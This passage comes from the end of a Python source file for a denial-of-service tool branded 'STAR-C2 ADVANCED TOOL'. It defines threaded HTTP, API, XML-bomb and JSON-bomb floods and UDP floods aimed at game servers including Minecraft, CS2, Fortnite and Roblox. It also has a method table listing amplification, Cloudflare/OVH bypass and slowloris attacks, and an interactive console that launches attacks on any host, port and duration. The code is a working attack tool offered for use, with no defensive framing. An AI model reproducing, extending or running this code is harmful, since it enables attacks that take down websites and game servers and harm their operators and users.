            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Pragma': 'no-cache',
            'Cache-Control': 'no-cache'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class MobileFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive'
        }
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.get(url, headers=headers, timeout=5, verify=False)
        except:
            pass

class APIFlood(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            'Connection': 'keep-alive'
        }
        data = json.dumps({
            'param1': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=100)),
            'param2': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=100))
        })
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + "/api/v1/test"
            requests.post(url, headers=headers, data=data, timeout=5, verify=False)
        except:
            pass

class XMLBomb(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Content-Type': 'application/xml',
            'Connection': 'keep-alive'
        }
        data = f"""<?xml version="1.0"?>
        <!DOCTYPE lolz [
        <!ENTITY lol "{"lol" * 1000}">
        <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
        <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
        ]>
        <lolz>&lol3;</lolz>"""
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "")
            requests.post(url, headers=headers, data=data, timeout=5, verify=False)
        except:
            pass

class JSONBomb(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=200)
        
    def attack(self):
        headers = {
            'User-Agent': ua.random,
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            'Connection': 'keep-alive'
        }
        data = json.dumps({
            'data': [{'key': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=1000))} for _ in range(100)]
        })
        try:
            url = f"http://{self.host}" + (f":{self.port}" if self.port != 80 else "") + "/api"
            requests.post(url, headers=headers, data=data, timeout=5, verify=False)
        except:
            pass

# -------------------- Game Attacks --------------------
class Minecraft(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\x01\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class CS2(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFFTSource Engine Query\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Rust(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\x00\x83\xFF\xFF\xFF\xFF\xFF\xFF\xFF' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Valheim(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\x05\x00\x00\x00\x00\x00\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Steam(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFFV\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class FiveM(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFFgetinfo xxx\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class CallOfDuty(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getstatus\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Quake(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFFgetstatus\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class ApexLegends(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getinfo\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Fortnite(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getserverinfo\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class GTAV(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getinfo\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class ARK(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\x00\x00\x00\x00\x00\x00\x00\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class DayZ(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getinfo\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Unturned(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getinfo\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Roblox(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\x00\x00\x00\x00\x00\x00\x00\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class RainbowSix(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getstatus\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class Battlefield(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\xFF\xFF\xFF\xFF\x00\x00\x00\x00getinfo\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

class AmongUs(TestThread):
    def __init__(self, host, port, duration):
        super().__init__(host, port, duration, threads=300)
        
    def attack(self):
        try:
            payload = b'\x00\x00\x00\x00\x00\x00\x00\x00' + os.urandom(1024)
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.sendto(payload, (self.ip, self.port))
            sock.close()
        except:
            pass

# -------------------- Helpers --------------------
def print_centered(text, width=80):
    cols, _ = shutil.get_terminal_size()
    if width > cols:
        width = cols - 4
    print(text.center(cols))

def print_stat(host, ip, port, method, duration):
    os.system('cls' if os.name == 'nt' else 'clear')
    width = 80
    
    print_centered(f"{CYAN}╔{'═'*width}╗", width)
    print_centered(f"{CYAN}║{' '*width}║", width)
    print_centered(f"{CYAN}║{'STARTING ATTACK'.center(width)}║", width)
    print_centered(f"{CYAN}║{' '*width}║", width)
    print_centered(f"{CYAN}║   Target: {host.ljust(width-11)}║", width)
    print_centered(f"{CYAN}║   IP: {ip.ljust(width-8)}║", width)
    print_centered(f"{CYAN}║   Port: {'none' if port == 0 else str(port).ljust(width-10)}║", width)
    print_centered(f"{CYAN}║   Method: {method.ljust(width-12)}║", width)
    print_centered(f"{CYAN}║   Duration: {str(duration).ljust(width-14)}s║", width)
    print_centered(f"{CYAN}║{' '*width}║", width)
    print_centered(f"{CYAN}╚{'═'*width}╝", width)
    print("\n"*3)

def show_methods():
    width = 80
    print_centered(f"{CYAN}╔{'═'*width}╗", width)
    print_centered(f"{CYAN}║{'METHODS'.center(width)}║", width)
    print_centered(f"{CYAN}╠{'═'*width}╣", width)
    
    # L4 Methods
    print_centered(f"{CYAN}║   {'-- L4 Layer Methods'.ljust(width-4)}║", width)
    for k, v in METHODS_L4.items():
        print_centered(f"{CYAN}║   {k.ljust(15)} - {v.ljust(width-22)}║", width)
    
    # L7 Methods
    print_centered(f"{CYAN}║   {'-- L7 Layer Methods'.ljust(width-4)}║", width)
    for k, v in METHODS_L7.items():
        print_centered(f"{CYAN}║   {k.ljust(15)} - {v.ljust(width-22)}║", width)
    
    # Game Methods
    print_centered(f"{CYAN}║   {'-- Game Methods'.ljust(width-4)}║", width)
    for k, v in METHODS_GAMES.items():
        print_centered(f"{CYAN}║   {k.ljust(15)} - {v.ljust(width-22)}║", width)
    
    print_centered(f"{CYAN}╚{'═'*width}╝", width)

def show_help():
    width = 80
    print_centered(f"{CYAN}╔{'═'*width}╗", width)
    print_centered(f"{CYAN}║{'HELP'.center(width)}║", width)
    print_centered(f"{CYAN}╠{'═'*width}╣", width)
    print_centered(f"{CYAN}║   {'methods'.ljust(20)} - Show available attack methods{' '*(width-45)}║", width)
    print_centered(f"{CYAN}║   {'attack [method] [host] [port] [time]'.ljust(20)} - Start attack{' '*(width-45)}║", width)
    print_centered(f"{CYAN}║   {'stop'.ljust(20)} - Stop all attacks{' '*(width-45)}║", width)
    print_centered(f"{CYAN}║   {'clear'.ljust(20)} - Clear screen{' '*(width-45)}║", width)
    print_centered(f"{CYAN}║   {'help'.ljust(20)} - Show this help{' '*(width-45)}║", width)
    print_centered(f"{CYAN}║   {'exit'.ljust(20)} - Exit program{' '*(width-45)}║", width)
    print_centered(f"{CYAN}╚{'═'*width}╝", width)

def stop_tests():
    global active_tests, stop_flag, packets_counter
    stop_flag = True
    for test in active_tests:
        test.stop()
    active_tests = []
    stop_flag = False
    print_centered(f"{YELLOW}[+] All attacks stopped - Sent {packets_counter} packets{RESET}")
    packets_counter = 0

def start_test(method, host, port, duration):
    try:
        ip = socket.gethostbyname(host)
    except:
        print_centered(f"{RED}[!] Cannot resolve host{RESET}")
        return

    print_stat(host, ip, port, ALL_METHODS[method], duration)

    cls_map = {
        # L4 Methods
        "udp": UDPFlood,
        "tcp": TCPFlood,
        "syn": SYNFlood,
        "ack": ACKFlood,
        "mix": MixFlood,
        "lag": LagPackets,
        "icmp": ICMPFlood,
        "dns": DNSAmplification,
        "ntp": NTPAmplification,
        "mem": MemcachedFlood,
        "char": CharGenFlood,
        "gre": GREFlood,
        "teardrop": Teardrop,
        "land": LANDAttack,
        "xmas": XMASFlood,
        "null": NULLFlood,
        
        # L7 Methods
        "http": HTTPFlood,
        "https": HTTPSFlood,
        "slowloris": Slowloris,
        "ovh-bypass": OVHBypass,
        "cloudflare-bypass": CloudFlareBypass,
        "post": POSTFlood,
        "random": RandomPaths,
        "socket": SocketFlood,
        "spoof": IPSpoof,
        "xmlrpc": XMLRPCPingback,
        "wordpress": WordPressPingback,
        "slowread": SlowRead,
        "apache": ApacheKiller,
        "goldeneye": GoldenEye,
        "bypass": BypassProtection,
        "head": HEADFlood,
        "options": OPTIONSFlood,
        "cookies": CookieBomb,
        "socks": SOCKSProxy,
        "proxy": ProxyFlood,
        "slowpost": SlowPOST,
        "pipelining": HTTPPipelining,
        "websocket": WebSocketFlood,
        "http2": HTTP2Flood,
        "browser": BrowserSimulator,
        "mobile": MobileFlood,
        "api": APIFlood,
        "xml": XMLBomb,
        "json": JSONBomb,
        
        # Game Methods
        "minecraft": Minecraft,
        "cs2": CS2,
        "rust": Rust,
        "valheim": Valheim,
        "steam": Steam,
        "fivem": FiveM,
        "cod": CallOfDuty,
        "quake": Quake,
        "apex": ApexLegends,
        "fortnite": Fortnite,
        "gtav": GTAV,
        "ark": ARK,
        "dayz": DayZ,
        "unturned": Unturned,
        "roblox": Roblox,
        "rainbowsix": RainbowSix,
        "battlefield": Battlefield,
        "amongus": AmongUs
    }

    cls = cls_map.get(method)
    if cls:
        t = cls(host, port, duration)
        active_tests.append(t)
        t.start()
    else:
        print_centered(f"{RED}[!] Invalid method{RESET}")

# -------------------- Main Interface --------------------
def main():
    os.system('cls' if os.name == 'nt' else 'clear')
    print_centered(f"{RED}╔{'═'*80}╗")
    print_centered(f"{RED}║{' '*80}║")
    print_centered(f"{RED}║{'STAR-C2 ADVANCED TOOL'.center(80)}║")
    print_centered(f"{RED}║{' '*80}║")
    print_centered(f"{RED}╚{'═'*80}╝")
    print("\n"*2)
    
    while True:
        try:
            cmd = input(f"{CYAN}Star-C2> {RESET}").strip().lower()
            
            if cmd == "exit":
                stop_tests()
                break
                
            elif cmd == "methods":
                show_methods()
                
            elif cmd.startswith("attack "):
                parts = cmd.split()
                if len(parts) != 5:
                    print_centered(f"{RED}[!] Usage: attack [method] [host] [port] [time]{RESET}")
                    continue
                    
                _, method, host, port, dur = parts
                
                if method not in ALL_METHODS:
                    print_centered(f"{RED}[!] Invalid method{RESET}")
                    continue
                    
                try:
                    port = int(port)
                    dur = int(dur)
                    start_test(method, host, port, dur)
                except ValueError:
                    print_centered(f"{RED}[!] Port and time must be numbers{RESET}")
                    
            elif cmd == "stop":
                stop_tests()
                
            elif cmd == "clear":
                os.system('cls' if os.name == 'nt' else 'clear')
                
            elif cmd == "help":
                show_help()
            else:
                print_centered(f"{RED}[!] Unknown command{RESET}")
        except KeyboardInterrupt:
            stop_tests()
            break

if __name__ == "__main__":
    main()